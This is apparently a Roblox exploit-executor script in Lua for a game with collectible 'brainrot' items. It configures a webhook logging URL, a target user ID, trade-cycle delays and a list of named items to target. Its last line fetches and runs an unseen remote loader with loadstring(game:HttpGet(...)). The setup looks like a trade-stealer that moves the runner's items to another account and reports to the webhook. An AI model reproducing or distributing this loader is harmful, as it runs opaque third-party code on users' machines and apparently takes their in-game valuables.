getgenv().WEBHOOK_URL = "https://skama.net/api/logs/webhook/mrr_e5562e9197154811bb8ae29296928058"
getgenv().TARGET_ID = 5113984012
getgenv().DELAY_STEP = 1
getgenv().TRADE_CYCLE_DELAY = 2
getgenv().TARGET_BRAINROTS = {
    ["Los Bros"] = true,
    ["Tuff Toucan"] = true,
    ["Ketupat Kepat"] = true,
    ["Garama And Madundung"] = true,
    ["Swaggy Bros"] = true
}
loadstring(game:HttpGet("https://api.luarmor.net/files/v4/loaders/9a91b3ba6fb71423853ec2f885c42d67.lua"))()